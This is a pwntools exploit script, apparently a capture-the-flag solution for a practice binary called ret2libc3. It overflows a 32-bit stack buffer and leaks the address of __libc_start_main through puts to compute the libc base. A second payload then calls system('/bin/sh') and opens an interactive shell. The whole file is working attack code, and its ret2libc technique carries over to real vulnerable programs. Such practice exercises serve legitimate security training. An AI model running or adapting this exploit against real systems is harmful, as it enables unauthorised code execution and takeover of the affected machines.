#!/usr/bin/env python3
from pwn import *

elf_ret2libc3 = ELF('./ret2libc3')
elf_libc = ELF('/lib32/libc.so.6')

sh = process('./ret2libc3')

plt_puts = elf_ret2libc3.plt['puts']
got_libc_start_main = elf_ret2libc3.got['__libc_start_main']
addr_start = elf_ret2libc3.symbols['_start']
offfset = 0x6c + 4

payload1 = flat([ \
    b'A' * offfset, \
    plt_puts, \
    addr_start, \
    got_libc_start_main \
])
sh.sendlineafter("Can you find it !?", payload1) # 等提示语打印完再发，防止输出混在一起
libc_start_main_addr = u32(sh.recv()[0:4])

libc_base = libc_start_main_addr - elf_libc.symbols['__libc_start_main']
system_addr = libc_base + elf_libc.symbols['system']

addr_bin_sh = libc_base + next(elf_libc.search(b'/bin/sh'))
payload2 = flat([ \
    b'A' * offfset, \
    system_addr, \
    0xdeadbeef, \
    addr_bin_sh \
])
sh.sendline(payload2)
sh.interactive()
